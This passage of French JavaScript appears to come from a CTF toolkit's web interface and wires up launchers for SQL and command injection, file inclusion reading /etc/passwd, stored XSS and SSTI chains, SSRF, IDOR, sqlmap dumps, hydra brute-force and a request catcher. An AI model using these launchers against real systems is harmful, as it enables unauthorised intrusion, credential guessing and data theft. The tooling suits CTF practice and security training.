    });
    out.textContent = formatResult(r);
  } catch (e) { out.textContent = "Erreur: " + e.message; }
});
$("#btn-xss-chain-run").addEventListener("click", async () => {
  const out = $("#xss-chain-output");
  const lfi = $("#xss-chain-lfi").value.trim();
  const ssrf = $("#xss-chain-ssrf").value.trim();
  if (!lfi && !ssrf) { alert("Donne un fichier à lire (ex: /flag.txt) ou une URL à atteindre (SSRF)."); return; }
  const lines = $("#xss-chain-steps").value.split("\n").map(l => l.trim()).filter(Boolean);
  if (!lines.length) { alert("Décris au moins une étape (METHODE|URL|DONNEES)."); return; }
  const steps = lines.map(line => {
    const [method, url, data] = line.split("|");
    return { method: (method || "POST").trim(), url: (url || "").trim(), data: data !== undefined ? data.trim() : null };
  });
  out.textContent = "Exécution de la chaîne…";
  try {
    const r = await API.post("/api/web/xss-chain-read", {
      steps, lfi_path: lfi || null, ssrf_url: lfi ? null : (ssrf || null),
    });
    out.textContent = formatResult(r);
  } catch (e) { out.textContent = "Erreur: " + e.message; }
});

// ── Lanceur unifié : une famille d'attaque = un formulaire généré depuis sa
// config (clé, libellé, aide) au lieu d'une carte à part par famille --
// les champs se préremplissent depuis l'URL/le point choisi à l'étape 2.
function buildFamilyField(f, idPrefix) {
  const id = `${idPrefix}-${f.key}`;
  const dflt = typeof f.default === "function" ? (f.default() || "") : (f.default || "");
  let input;
  if (f.type === "select") {
    const opts = typeof f.options === "function" ? f.options() : f.options;
    input = `<select id="${id}">` + opts.map(o =>
      `<option value="${o}" ${o === dflt ? "selected" : ""}>${escapeHtml(o)}</option>`).join("") + `</select>`;
  } else if (f.type === "checkbox") {
    return `<div class="field-row checkbox-row"><label class="field-label"><input type="checkbox" id="${id}" ${dflt ? "checked" : ""}> ${escapeHtml(f.label)}</label>${f.help ? `<span class="field-help">${escapeHtml(f.help)}</span>` : ""}</div>`;
  } else if (f.type === "textarea") {
    input = `<textarea id="${id}" rows="${f.rows || 2}" placeholder="${escapeHtml(f.placeholder || "")}">${escapeHtml(dflt)}</textarea>`;
  } else {
    input = `<input type="text" id="${id}" placeholder="${escapeHtml(f.placeholder || "")}" value="${escapeHtml(dflt)}">`;
  }
  return `<div class="field-row"><label class="field-label" for="${id}">${escapeHtml(f.label)}</label>${input}${f.help ? `<span class="field-help">${escapeHtml(f.help)}</span>` : ""}</div>`;
}
function renderFamilyFields(containerId, idPrefix, fields) {
  $("#" + containerId).innerHTML = fields.map(f => buildFamilyField(f, idPrefix)).join("");
}
function collectFamilyValues(idPrefix, fields) {
  const out = {};
  for (const f of fields) {
    const el = document.getElementById(`${idPrefix}-${f.key}`);
    if (!el) continue;
    let v = f.type === "checkbox" ? el.checked : el.value;
    if (f.transform && v) v = f.transform(v);
    if (v === "" || v === undefined || v === null) continue;
    out[f.key] = v;
  }
  return out;
}

const ID_RANGE_HELP = "deux nombres séparés par une virgule, ex: 1,50 -- essaie chaque ID de cette plage";

// Point d'injection libre : {PAYLOAD} ne se limite plus à l'URL/au corps POST.
// Mets {PAYLOAD} dans le cookie ou dans un en-tête ci-dessous et le payload y
// est injecté à chaque requête (SQLi/commande/LFI dans un cookie, un
// X-Forwarded-For, etc.) -- plus besoin de remplir une valeur à la main.
function parseHeaderLines(s) {
  const h = {};
  for (const line of s.split("\n")) {
    const i = line.indexOf(":");
    if (i < 0) continue;
    const k = line.slice(0, i).trim();
    if (k) h[k] = line.slice(i + 1).trim();
  }
  return h;
}
const INJECT_COOKIE_FIELD = {
  key: "cookie", label: "Cookie (optionnel -- {PAYLOAD} injecte DANS le cookie)",
  placeholder: "session=abc; id={PAYLOAD}",
  help: "cookie envoyé à chaque requête. Mets {PAYLOAD} ici pour injecter dans le cookie au lieu de l'URL/du corps.",
};
const INJECT_HEADERS_FIELD = {
  key: "headers", type: "textarea",
  label: "En-têtes en plus (optionnel -- {PAYLOAD} possible)",
  placeholder: "X-Forwarded-For: {PAYLOAD}\nAuthorization: Bearer ...",
  help: "un en-tête par ligne : Nom: valeur. {PAYLOAD} dans une valeur l'injecte dans cet en-tête.",
  transform: parseHeaderLines,
};
const ATTACK_FAMILIES = {
  bypass: {
    label: "Contournement d'en-tête (IP/LAN, user-agent admin...)",
    endpoint: "/api/web/bypass-sweep",
    fields: [
      { key: "url", label: "URL", default: () => $("#web-url").value.trim(), help: "la page qui semble vérifier d'où vient la requête (message \"accès réservé au LAN\"...)" },
      { key: "cookie", label: "Cookie (optionnel)", help: "si la page nécessite d'être déjà connecté" },
    ],
  },
  weakauth: {
    label: "Identifiants faibles (Basic Auth ou formulaire de connexion)",
    endpoint: "/api/web/weak-auth-sweep",
    fields: [
      { key: "url", label: "URL", default: () => $("#web-url").value.trim(), help: "la page de connexion (bandeau 401 ou formulaire login/mot de passe)" },
    ],
  },
  sqli: {
    label: "Injection SQL (détection + extraction automatique)",
    endpoint: "/api/web/sqli/auto-detect",
    fields: [
      { key: "url_template", label: "URL avec {PAYLOAD}", default: () => webSelected?.url_template || $("#web-url").value.trim(), help: "{PAYLOAD} marque où injecter dans l'URL, ex: item.php?id={PAYLOAD}" },
      { key: "method", label: "Méthode", type: "select", options: ["GET", "POST"], default: () => webSelected?.method || "GET" },
      { key: "data_template", label: "Corps POST (optionnel)", default: () => webSelected?.data_template || "", help: "si {PAYLOAD} est dans le corps plutôt que l'URL, ex: login=admin&pass={PAYLOAD}" },
      { key: "base_value", label: "Valeur de base", default: "1", help: "une valeur légitime à faire varier (un id existant, un login...)" },
      { key: "engine", label: "Moteur SQL", type: "select", options: ["mysql", "postgres", "mssql", "sqlite"], help: "pour choisir les bonnes fonctions au moment d'extraire une donnée" },
      { key: "query", label: "Donnée à extraire", default: "database()", help: "sous-requête SQL lue caractère par caractère une fois l'injection confirmée" },
      INJECT_COOKIE_FIELD, INJECT_HEADERS_FIELD,
    ],
  },
  cmdi: {
    label: "Injection de commande (sortie reflétée dans la page)",
    endpoint: "/api/web/cmdi/auto-detect",
    fields: [
      { key: "url_template", label: "URL avec {PAYLOAD}", default: () => webSelected?.url_template || $("#web-url").value.trim(), help: "{PAYLOAD} marque où injecter, ex: ping.php?ip={PAYLOAD}" },
      { key: "method", label: "Méthode", type: "select", options: ["GET", "POST"], default: () => webSelected?.method || "GET" },
      { key: "data_template", label: "Corps POST (optionnel)", default: () => webSelected?.data_template || "" },
      { key: "base_value", label: "Valeur de base", default: "127.0.0.1", help: "ex: une IP légitime si le champ sert à un ping" },
      INJECT_COOKIE_FIELD, INJECT_HEADERS_FIELD,
    ],
  },
  idor: {
    label: "IDOR / énumération d'ID (accès à la ressource d'un autre)",
    endpoint: "/api/web/idor-sweep",
    fields: [
      { key: "url_template", label: "URL avec {ID}", default: () => $("#web-url").value.trim(), help: "remplace l'id numérique de l'URL par {ID}, ex: note.php?id={ID}" },
      { key: "id_range", label: "Plage d'ID", placeholder: "1,50", help: ID_RANGE_HELP, transform: v => v.split(",").map(n => parseInt(n.trim(), 10)) },
      { key: "cookie", label: "Cookie (optionnel)", help: "ton propre cookie de session, pour voir si tu accèdes aux notes des AUTRES" },
    ],
  },
  xss_chain: {
    label: "XSS stockée -> export PDF/rapport (découverte automatique)",
    endpoint: "/api/web/xss-chain-auto",
    fields: [
      { key: "url", label: "URL où le champ ressort", default: () => $("#web-url").value.trim(), help: "export, profil, generate.php... -- l'outil trouve seul inscription/connexion" },
      { key: "lfi_path", label: "Fichier à lire", placeholder: "/flag.txt", help: "si le moteur de rendu (PDF...) peut lire un fichier local" },
      { key: "ssrf_url", label: "ou URL à atteindre (SSRF)", placeholder: "http://127.0.0.1/admin", help: "si plutôt une requête réseau interne à faire faire au serveur" },
    ],
  },
  xss_stored: {
    label: "XSS stockée -> plusieurs pages (sans export, crawl direct)",
    endpoint: "/api/web/xss/probe-stored",
    fields: [
      { key: "url_template", label: "URL/action avec {PAYLOAD}", default: () => webSelected?.url_template || "", help: "le formulaire qui enregistre la valeur (profil, commentaire...)" },
      { key: "method", label: "Méthode", type: "select", options: ["GET", "POST"], default: () => webSelected?.method || "GET" },
      { key: "data_template", label: "Corps POST (optionnel)", default: () => webSelected?.data_template || "" },
      { key: "source_page", label: "Page où se trouve ce champ (optionnel)", default: () => $("#web-url").value.trim(), help: "pour suivre ses liens (panel admin, export...)" },
      { key: "echo_urls", label: "Pages à revérifier en plus (une par ligne)", type: "textarea", transform: v => v.split("\n").map(s => s.trim()).filter(Boolean) },
      INJECT_COOKIE_FIELD, INJECT_HEADERS_FIELD,
    ],
  },
  ssti_stored: {
    label: "SSTI stockée -> plusieurs pages (6 moteurs de template)",
    endpoint: "/api/web/ssti/probe-stored",
    fields: [
      { key: "url_template", label: "URL/action avec {PAYLOAD}", default: () => webSelected?.url_template || "" },
      { key: "method", label: "Méthode", type: "select", options: ["GET", "POST"], default: () => webSelected?.method || "GET" },
      { key: "data_template", label: "Corps POST (optionnel)", default: () => webSelected?.data_template || "" },
      { key: "source_page", label: "Page où se trouve ce champ (optionnel)", default: () => $("#web-url").value.trim() },
      { key: "echo_urls", label: "Pages à revérifier en plus (une par ligne)", type: "textarea", transform: v => v.split("\n").map(s => s.trim()).filter(Boolean) },
      INJECT_COOKIE_FIELD, INJECT_HEADERS_FIELD,
    ],
  },
  lfi: {
    label: "Inclusion de fichier / traversée (LFI, lit /etc/passwd, flag...)",
    endpoint: "/api/web/lfi/test",
    fields: [
      { key: "url_template", label: "URL avec {PAYLOAD}", default: () => webSelected?.url_template || $("#web-url").value.trim(), help: "{PAYLOAD} marque où va le chemin, ex: page.php?file={PAYLOAD}" },
      { key: "method", label: "Méthode", type: "select", options: ["GET", "POST"], default: () => webSelected?.method || "GET" },
      { key: "data_template", label: "Corps POST (optionnel)", default: () => webSelected?.data_template || "" },
      INJECT_COOKIE_FIELD, INJECT_HEADERS_FIELD,
    ],
  },
  readfile: {
    label: "Lire un fichier distant (voir un fichier interdit : /etc/passwd, source, flag)",
    endpoint: "/api/web/read-remote-file",
    fields: [
      { key: "url_template", label: "URL avec {PAYLOAD}", default: () => webSelected?.url_template || $("#web-url").value.trim(), help: "{PAYLOAD} à l'emplacement du nom de fichier, ex: ?page={PAYLOAD}" },
      { key: "target_file", label: "Fichier à lire", default: "/etc/passwd", help: "ex: /etc/passwd, /flag.txt, config.php, index.php" },
      { key: "method", label: "Méthode", type: "select", options: ["GET", "POST"], default: () => webSelected?.method || "GET" },
      { key: "data_template", label: "Corps POST (optionnel)", default: () => webSelected?.data_template || "" },
      INJECT_COOKIE_FIELD, INJECT_HEADERS_FIELD,
    ],
  },
  open_redirect: {
    label: "Redirection ouverte (next=, url=, redirect= vers un site externe)",
    endpoint: "/api/web/open-redirect",
    fields: [
      { key: "url_template", label: "URL avec {PAYLOAD}", default: () => webSelected?.url_template || $("#web-url").value.trim(), help: "{PAYLOAD} à la place de la valeur de redirection, ex: /go?next={PAYLOAD}" },
      { key: "cookie", label: "Cookie (optionnel)" },
    ],
  },
  cors: {
    label: "CORS mal configuré (origine reflétée, vol de session)",
    endpoint: "/api/web/cors-check",
    fields: [
      { key: "url", label: "URL de l'API/ressource", default: () => $("#web-url").value.trim(), help: "une URL qui renvoie des données sensibles (profil, /api/me...)" },
      { key: "cookie", label: "Cookie (optionnel)" },
    ],
  },
  graphql: {
    label: "GraphQL : introspection du schéma (requêtes, mutations, flag)",
    endpoint: "/api/web/graphql-introspect",
    fields: [
      { key: "url", label: "Endpoint GraphQL", default: () => $("#web-url").value.trim(), help: "souvent /graphql, /api/graphql, /query" },
      { key: "cookie", label: "Cookie (optionnel)" },
    ],
  },
  sensitive: {
    label: "Fichiers sensibles exposés (.git, .env, backups, dumps SQL...)",
    endpoint: "/api/web/sensitive-files",
    fields: [
      { key: "url", label: "Base du site", default: () => $("#web-url").value.trim(), help: "la racine, ex: http://cible:8080/ -- sonde ~35 chemins connus" },
      { key: "cookie", label: "Cookie (optionnel)" },
    ],
  },
  catcher: {
    label: "XSS/SSRF -> bot admin (démarre un récepteur local)",
    endpoint: "/api/web/catcher/start",
    fields: [],
    note: "Démarre un petit serveur qui enregistre toute requête reçue -- donne l'URL obtenue comme destination du payload, puis utilise la carte \"bot admin\" plus bas pour vérifier/arrêter. Ne marche que si la cible peut atteindre cette machine (réseau local ou tunnel ngrok pointé dessus).",
  },
};

function refreshAttackFamilyFields() {
  const key = $("#attack-family-select").value;
  const fam = ATTACK_FAMILIES[key];
  if (!fam) return;
  renderFamilyFields("attack-family-fields", "attack", fam.fields);
  $("#attack-family-output").textContent = fam.note || "";
}
(function initAttackFamilySelect() {
  const sel = $("#attack-family-select");
  sel.innerHTML = Object.entries(ATTACK_FAMILIES).map(([k, f]) => `<option value="${k}">${escapeHtml(f.label)}</option>`).join("");
  sel.addEventListener("change", refreshAttackFamilyFields);
})();
$("#btn-attack-launch").addEventListener("click", async () => {
  const key = $("#attack-family-select").value;
  const fam = ATTACK_FAMILIES[key];
  const out = $("#attack-family-output");
  const body = { ...collectFamilyValues("attack", fam.fields), via_caido: viaCaido() };
  out.textContent = "…";
  try {
    const r = await API.post(fam.endpoint, body);
    out.textContent = formatResult(r);
    if (key === "catcher" && r.catcher_id) currentCatcherId = r.catcher_id;
  } catch (e) { out.textContent = "Erreur: " + e.message; }
});

// Découpe une ligne d'arguments comme un shell le ferait (guillemets simples
// ou doubles pour les valeurs avec espace) -- pour lancer n'importe quel
// outil avec EXACTEMENT les flags qu'on tape, comme dans un terminal, sans
// se limiter aux champs pré-prévus ci-dessous.
function splitShellArgs(s) {
  if (!s) return [];
  const out = [];
  const re = /"([^"]*)"|'([^']*)'|(\S+)/g;
  let m;
  while ((m = re.exec(s))) out.push(m[1] ?? m[2] ?? m[3]);
  return out;
}
const EXTRA_ARGS_FIELD = {
  key: "extra", label: "Arguments en plus (comme dans un terminal)",
  placeholder: "ex: --level 5 --risk 3 --dbms=mysql -p id",
  help: "N'importe quel flag en plus de l'outil, tel qu'on l'écrirait en ligne de commande -- rien n'est limité aux champs ci-dessus.",
};

const TOOL_FAMILIES = {
  recon: {
    label: "Recon (en-têtes HTTP + whatweb)",
    endpoint: "/api/web/recon", fields: [],
    buildBody: () => ({ url: $("#web-url").value.trim(), via_caido: viaCaido() }),
  },
  fuzz: {
    label: "Fuzzing de répertoires/fichiers",
    endpoint: "/api/web/fuzz",
    fields: [
      { key: "tool", label: "Outil", type: "select", options: ["ffuf", "gobuster", "feroxbuster"], help: "ffuf a besoin de FUZZ dans l'URL ci-dessus ; les autres fuzzent le chemin directement" },
      { key: "wordlist", label: "Dictionnaire", type: "select", options: () => fuzzWordlistKeys.length ? fuzzWordlistKeys : ["(aucun -- installe seclists)"] },
      { key: "ext", label: "Extensions (optionnel)", placeholder: "php,txt,html" },
      EXTRA_ARGS_FIELD,
    ],
    buildBody: v => ({
      url: $("#web-url").value.trim(), wordlist_key: v.wordlist, extensions: v.ext || null, tool: v.tool,
      ctf: state.ctf || null, cat: state.cat || null, chall: state.chall || null, via_caido: viaCaido(),
      extra_args: splitShellArgs(v.extra),
    }),
  },
  sqlmap: {
    label: "sqlmap (détection/extraction SQLi avancée)",
    endpoint: "/api/web/sqlmap",
    fields: [
      { key: "data", label: "Données POST (optionnel)", help: "ex: id=1&submit=1 -- laisse vide pour une injection dans l'URL" },
      { key: "cookie", label: "Cookie (optionnel)" },
      { key: "dump", label: "--dump (extraire les tables trouvées)", type: "checkbox" },
      EXTRA_ARGS_FIELD,
    ],
    buildBody: v => ({
      url: $("#web-url").value.trim(), data: v.data || null, cookie: v.cookie || null, dump: !!v.dump,
      via_caido: viaCaido(), extra_args: splitShellArgs(v.extra),
    }),
  },
  hydra: {
    label: "Dictionnaire / brute-force (hydra)",
    endpoint: "/api/web/hydra",
    fields: [
      { key: "service", label: "Service", placeholder: "ssh, ftp, http-get, http-post-form...", help: "pour une page protégée par mot de passe HTTP (401), utilise http-get ou https-get" },
      { key: "user", label: "Utilisateur (optionnel)" },
      { key: "wordlist", label: "Dictionnaire de mots de passe", type: "select",
        options: ["passwords-small", "passwords-top100", "rockyou"],
        help: "passwords-small = 110 mots courants (rapide, par défaut) ; rockyou = 14M, à réserver à une cible locale" },
      EXTRA_ARGS_FIELD,
    ],
    buildBody: v => {
      const service = (v.service || "").trim();
      const rawUrl = $("#web-url").value.trim();
      let target = rawUrl;
      if (/^https?-/.test(service) || service === "http" || service === "https") {
        try {
          const u = new URL(rawUrl);
          target = `${service}://${u.host}${u.pathname}${u.search}`;
        } catch (e) { /* URL invalide -- laisse hydra renvoyer l'erreur */ }
      }
      return {
        target, service, user: v.user || null, password_wordlist_key: v.wordlist || "passwords-small",
        extra_args: splitShellArgs(v.extra),
      };
    },
  },
  nuclei: {
    label: "nuclei (scan de signatures de vulnérabilités connues)",
    endpoint: "/api/web/nuclei",
    fields: [EXTRA_ARGS_FIELD],
    buildBody: v => ({ url: $("#web-url").value.trim(), via_caido: viaCaido(), extra_args: splitShellArgs(v.extra) }),
  },
};

function refreshToolFamilyFields() {
  const key = $("#tool-family-select").value;
  const fam = TOOL_FAMILIES[key];
  if (!fam) return;
  renderFamilyFields("tool-family-fields", "tool", fam.fields);
}
(function initToolFamilySelect() {
  const sel = $("#tool-family-select");
  if (!sel) return;
  sel.innerHTML = Object.entries(TOOL_FAMILIES).map(([k, f]) => `<option value="${k}">${escapeHtml(f.label)}</option>`).join("");
  sel.addEventListener("change", refreshToolFamilyFields);
  refreshToolFamilyFields();
})();
$("#btn-tool-launch")?.addEventListener("click", async () => {
  const key = $("#tool-family-select").value;
  const fam = TOOL_FAMILIES[key];
  const url = $("#web-url").value.trim();
  if (!url) { alert("Indique d'abord une URL (étape 1)."); return; }
  const out = $("#tool-family-output");
  out.textContent = "…";
  try {
    const values = collectFamilyValues("tool", fam.fields);
    out.textContent = formatResult(await API.post(fam.endpoint, fam.buildBody(values)));
  } catch (e) { out.textContent = "Erreur: " + e.message; }
});

// ── Requête brute (Repeater) : coller une requête HTTP entière et soit
// l'envoyer telle quelle, soit la donner à un moteur d'injection existant --
// {PAYLOAD} peut être N'IMPORTE OÙ (chemin, en-tête, cookie, corps), on ne
// découpe plus en champs séparés. Le Cookie reste dans les en-têtes : le
// backend y substitue {PAYLOAD} comme dans tout autre en-tête.
function parseRawRequest(raw) {
  const text = (raw || "").replace(/\r\n/g, "\n").replace(/\r/g, "\n");
  const sep = text.indexOf("\n\n");
  const head = sep >= 0 ? text.slice(0, sep) : text;
  const body = sep >= 0 ? text.slice(sep + 2) : "";
  const lines = head.split("\n").filter(l => l.length);
  if (!lines.length) throw new Error("requête vide");
  const m = lines[0].match(/^(\S+)\s+(\S+)(?:\s+HTTP\/[\d.]+)?\s*$/);
  if (!m) throw new Error("première ligne invalide (attendu : MÉTHODE /chemin HTTP/1.1)");
  const method = m[1].toUpperCase();
  let path = m[2];
  const headers = {};
  let host = "";
  for (const line of lines.slice(1)) {
    const c = line.indexOf(":");
    if (c < 0) continue;
    const k = line.slice(0, c).trim();
    const v = line.slice(c + 1).trim();
    const lk = k.toLowerCase();
    if (lk === "host") { host = v; continue; }
    if (lk === "content-length") continue; // recalculé par httpx après substitution
    headers[k] = v;
  }
  if (!/^https?:\/\//i.test(path)) {
    if (!host) throw new Error("en-tête Host manquant (nécessaire pour construire l'URL)");
    let scheme = "http";
    try { if (new URL($("#web-url").value.trim()).protocol === "https:") scheme = "https"; } catch (e) { /* URL en haut vide/invalide */ }
    path = scheme + "://" + host + (path.startsWith("/") ? path : "/" + path);
  }
  return { method, url: path, headers, body: body.length ? body : null };
}

$("#btn-raw-launch")?.addEventListener("click", async () => {
  const out = $("#raw-output");
  out.textContent = "…";
  let p;
  try { p = parseRawRequest($("#raw-req").value); }
  catch (e) { out.textContent = "Erreur de lecture de la requête : " + e.message; return; }
  const engine = $("#raw-engine").value;
  const vc = viaCaido();
  if (engine !== "send") {
    const hay = p.url + " " + (p.body || "") + " " + Object.values(p.headers).join(" ");
    if (!hay.includes("{PAYLOAD}")) {
      out.textContent = "Mets {PAYLOAD} quelque part dans la requête (chemin, en-tête, cookie ou corps) pour ce moteur.";
      return;
    }
  }
  const RAW_ENGINES = {
    send:        { ep: "/api/web/request",           tmpl: false },
    sqli:        { ep: "/api/web/sqli/auto-detect",  tmpl: true, extra: { base_value: "1" } },
    cmdi:        { ep: "/api/web/cmdi/auto-detect",  tmpl: true, extra: { base_value: "" } },
    lfi:         { ep: "/api/web/lfi/test",          tmpl: true },
    xss_stored:  { ep: "/api/web/xss/probe-stored",  tmpl: true },
    ssti_stored: { ep: "/api/web/ssti/probe-stored", tmpl: true },
  };
  const cfg = RAW_ENGINES[engine];
  const body = cfg.tmpl
    ? { url_template: p.url, method: p.method, data_template: p.body, headers: p.headers, via_caido: vc, ...(cfg.extra || {}) }
    : { url: p.url, method: p.method, data: p.body, headers: p.headers, via_caido: vc };
  try { out.textContent = formatResult(await API.post(cfg.ep, body)); }
  catch (e) { out.textContent = "Erreur: " + e.message; }
});

let currentCatcherId = null;
$("#btn-catcher-start").addEventListener("click", async () => {
  const out = $("#catcher-output");
  out.textContent = "…";
  try {
    const r = await API.post("/api/web/catcher/start", {});
    currentCatcherId = r.catcher_id;
    out.textContent = formatResult(r);
  } catch (e) { out.textContent = "Erreur: " + e.message; }
});
$("#btn-catcher-poll").addEventListener("click", async () => {
  const out = $("#catcher-output");
  if (!currentCatcherId) { alert("Démarre d'abord un catcher."); return; }
  out.textContent = "…";
  try {
    const r = await API.post("/api/web/catcher/poll", { catcher_id: currentCatcherId });
    out.textContent = formatResult(r);
  } catch (e) { out.textContent = "Erreur: " + e.message; }
});
$("#btn-catcher-stop").addEventListener("click", async () => {
  const out = $("#catcher-output");
  if (!currentCatcherId) { alert("Aucun catcher en cours."); return; }
  out.textContent = "…";
  try {
    const r = await API.post("/api/web/catcher/stop", { catcher_id: currentCatcherId });
    out.textContent = formatResult(r);
    currentCatcherId = null;
  } catch (e) { out.textContent = "Erreur: " + e.message; }
});

// ── PWN / PROG ───────────────────────────────────────────────────────
// Terminal ligne par ligne (une ligne reçue = un élément, pour pouvoir y
// sélectionner un nombre à la souris) et RÈGLES de réponse : chacune a un
// déclencheur (regex), des variables extraites par regex (générées depuis
// la sélection) et une formule (calc.py, entiers exacts) ou un script
// Python. La première règle qui correspond répond ; le mode automatique
// tourne côté serveur (cf. routers/pwn.py, prog_rules.py).
const PWN_SCRIPT_TEMPLATE = `def reponse(q, v):
    # q : tout ce que le serveur a envoyé depuis ta dernière réponse
    # v : les variables de cette règle (dict), ex. v["a"]
    # Renvoie la réponse (texte, nombre, liste ou octets),
    # ou None pour attendre la suite de la question.
    n = nums(q)            # tous les entiers du texte
    return sum(n)
`;
const pwn = {
  rules: [],           // [{ trigger, vars:[{name, regex, all}], mode, formula, script, newline, enabled }]
  active: 0,
  sinceSend: "",       // reçu depuis la dernière réponse envoyée
  lastBlock: "",       // bloc précédent (si rien de neuf depuis l'envoi)
  curLine: null,       // ligne reçue en cours (pas encore terminée par \n)
  auto: false,
  previewTimer: null,
};
const PWN_VAR_NAMES = "abcdefghijklmnopqrstuvwxyz".split("");
// Remises en forme proposées par bloc (doit suivre FORMATS de prog_rules.py).
const PWN_FORMATS = [
  ["", "telle quelle"], ["base64", "→ base64"], ["base64_decode", "base64 → texte"],
  ["hex", "→ hex"], ["unhex", "hex → texte"], ["reverse", "inverser"],
  ["upper", "MAJUSCULES"], ["lower", "minuscules"], ["strip", "sans espaces"],
  ["int", "nombre"], ["urlenc", "URL encode"], ["urldec", "URL decode"],
];
function newPwnRule() { return { trigger: "", vars: [], mode: "formula", formula: "", script: "", newline: true, enabled: true, useBlocks: true, blockTree: null }; }
function activeRule() {
  if (!pwn.rules.length) pwn.rules.push(newPwnRule());
  pwn.active = Math.max(0, Math.min(pwn.active, pwn.rules.length - 1));
  return pwn.rules[pwn.active];
}

function pwnScrollIfNeeded(term) {
  termFollow(term);
  while (term.childElementCount > 3000) term.firstElementChild.remove();
}
function pwnLog(cls, text) {
  const term = termAutoScroll($("#pwn-terminal"));
  pwn.curLine = null;
  const line = document.createElement("div");
  line.className = cls;
  line.textContent = text;
  term.appendChild(line);
  pwnScrollIfNeeded(term);
}
function pwnAppendRecv(text) {
  const term = termAutoScroll($("#pwn-terminal"));
  const parts = text.replace(/\r/g, "").split("\n");
  parts.forEach((part, idx) => {
    if (!pwn.curLine) {
      pwn.curLine = document.createElement("div");
      pwn.curLine.className = "recv";
      term.appendChild(pwn.curLine);
    }
    pwn.curLine.textContent += part;
    if (idx < parts.length - 1) pwn.curLine = null;
  });
  pwnScrollIfNeeded(term);
}
function setPwnStatus(cls, text) {
  const el = $("#pwn-status");
  el.className = "status " + cls;
  el.textContent = text;
}
function pwnSource() { return pwn.sinceSend.trim() ? pwn.sinceSend : pwn.lastBlock; }
function pwnConnected() { return state.pwnWs && state.pwnWs.readyState === WebSocket.OPEN && state.pwnConnected; }
function pwnSendWs(obj) {
  if (!pwnConnected()) { showToast("Pas connecté : clique <b>Connecter</b> d'abord.", 4000, "fail"); return false; }
  state.pwnWs.send(JSON.stringify(obj));
  return true;
}
// Attend que la connexion au service soit établie (ou échoue / expire).
function waitPwnConnected(timeout = 12000) {
  return new Promise(resolve => {
    if (pwnConnected()) return resolve(true);
    const t0 = Date.now();
    const iv = setInterval(() => {
      if (pwnConnected()) { clearInterval(iv); resolve(true); }
      else if (Date.now() - t0 > timeout || (state.pwnWs && state.pwnWs.readyState === WebSocket.CLOSED)) { clearInterval(iv); resolve(false); }
    }, 100);
  });
}

// ── sauvegarde par challenge (règles, options, host/port) ──
const PWN_OPT_IDS = ["pwn-stop", "pwn-initial", "pwn-max", "pwn-debounce", "pwn-host", "pwn-port"];
function pwnStoreKey() { return state.chall ? `ctftk-pwn:${state.ctf}/${state.cat}/${state.chall}` : "ctftk-pwn:_"; }
function pwnSave() {
  try {
    const opts = Object.fromEntries(PWN_OPT_IDS.map(id => [id, $("#" + id).value]));
    localStorage.setItem(pwnStoreKey(), JSON.stringify({ v: 2, rules: pwn.rules, active: pwn.active, opts }));
  } catch { /* stockage plein ou interdit : pas grave */ }
}
function pwnLoad() {
  let c = null;
  try { c = JSON.parse(localStorage.getItem(pwnStoreKey()) || "null"); } catch { c = null; }
  if (c && c.v === 2) {
    pwn.rules = c.rules || []; pwn.active = c.active || 0;
    for (const [id, val] of Object.entries(c.opts || {})) if ($("#" + id) && val !== undefined && val !== "") $("#" + id).value = val;
  } else if (c && (c.vars || c.formula)) {       // ancien format : une seule règle
    pwn.rules = [{ ...newPwnRule(), vars: c.vars || [], formula: c.formula || "" }];
    pwn.active = 0;
    if (c.host) $("#pwn-host").value = c.host;
    if (c.port) $("#pwn-port").value = c.port;
  } else {
    pwn.rules = []; pwn.active = 0;
  }
  activeRule();
  renderPwnRules();
}

// ── connexion ──
$("#btn-pwn-connect").addEventListener("click", (e) => {
  if (state.pwnWs) { try { state.pwnWs.close(); } catch { /* déjà fermé */ } }
  const btn = e.currentTarget;
  setBtnPhase(btn, "busy");
  const proto = location.protocol === "https:" ? "wss" : "ws";
  const ws = new WebSocket(`${proto}://${location.host}/api/pwn/ws`);
  state.pwnWs = ws; state.pwnConnected = false;
  pwnSave();
  ws.onopen = () => ws.send(JSON.stringify({ action: "connect", host: $("#pwn-host").value.trim(), port: parseInt($("#pwn-port").value, 10) }));
  ws.onmessage = (ev) => {
    if (ws !== state.pwnWs) return;
    const msg = JSON.parse(ev.data);
    if (msg.type === "status") {
      state.pwnConnected = !!msg.connected;
      if (msg.connected) {
        setPwnStatus("connected", `connecté ${msg.host}:${msg.port}`);
        pwnLog("status-line", `── connecté à ${msg.host}:${msg.port} ──`);
        pwn.sinceSend = ""; pwn.lastBlock = "";
        setBtnPhase(btn, "ok");
      } else {
        setPwnStatus("error", "déconnecté");
        pwnLog("status-line", `── déconnecté : ${msg.reason || ""} ──`);
        if (btn.classList.contains("is-busy")) {
          setBtnPhase(btn, "fail");
          showToast(`Connexion impossible : ${escapeHtml(msg.reason || "?")}`, 6000, "fail");
        }
      }
    } else if (msg.type === "recv") {
      const text = bytesToPrintable(hexToBytes(msg.data));
      state.pwnLastRecv = text;
      pwn.sinceSend += text;
      pwnAppendRecv(text);
      if (!pwn.auto) schedulePwnPreview();
    } else if (msg.type === "sent") {
      pwnLog("sent", `>> ${msg.text}` + (msg.auto && msg.rule >= 0 ? `   (règle ${msg.rule + 1})` : ""));
      if (pwn.sinceSend.trim()) pwn.lastBlock = pwn.sinceSend;
      pwn.sinceSend = "";
    } else if (msg.type === "auto") {
      onPwnAuto(msg);
    } else if (msg.type === "error") {
      pwnLog("status-line", "[erreur] " + msg.message);
      showToast(escapeHtml(msg.message), 5000, "fail");
    }
  };
  ws.onclose = () => {
    if (ws !== state.pwnWs) return;
    state.pwnConnected = false;
    setPwnStatus("", "déconnecté");
    if (pwn.auto) onPwnAuto({ state: "stopped", reason: "connexion perdue" });
  };
});
$("#btn-pwn-close").addEventListener("click", () => { pwnSendWs({ action: "close" }); });
$("#btn-pwn-clear").addEventListener("click", () => { $("#pwn-terminal").innerHTML = ""; pwn.curLine = null; });

function pwnSendTyped() {
  const data = $("#pwn-send-data").value;
  const ok = pwnSendWs({ action: "send", data, encoding: $("#pwn-encoding").value, newline: $("#pwn-newline").checked });
  if (ok) { $("#pwn-send-data").select(); setBtnPhase($("#btn-pwn-send"), "ok"); }
}
$("#btn-pwn-send").addEventListener("click", pwnSendTyped);
$("#pwn-send-data").addEventListener("keydown", (e) => { if (e.key === "Enter") { e.preventDefault(); pwnSendTyped(); } });

// ── sélection -> variable / déclencheur ──
function escapeRe(s) { return s.replace(/[.*+?^${}()|[\]\\\/]/g, "\\$&"); }
// Contexte générique : les nombres deviennent \d+ (ils changent à chaque
// question) et les espaces \s+ ; le reste est littéral.
function genericRe(s) {
